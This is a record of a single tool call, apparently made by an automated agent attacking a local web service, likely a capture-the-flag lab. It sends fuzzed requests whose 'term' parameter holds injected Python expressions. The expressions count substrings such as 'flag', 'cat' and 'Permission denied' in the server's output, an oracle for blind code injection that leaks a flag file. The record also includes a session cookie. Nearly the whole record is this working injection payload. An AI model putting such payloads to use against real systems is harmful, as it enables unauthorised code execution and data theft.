# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"include-code":"200","max-body-size":60,"max-requests":8,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["S().__len__()*1","S().count(%27Permission%27)*1","S().count(%27denied%27)*1","S().count(%27cat%27)*1","S().count(%27%5Cn%27)*1","S().count(%27flag%27)*1","S().count(%27f%27)*100","S().count(%27lag%27)*100"]}},"identifier":"error_msg_oracle"}
```

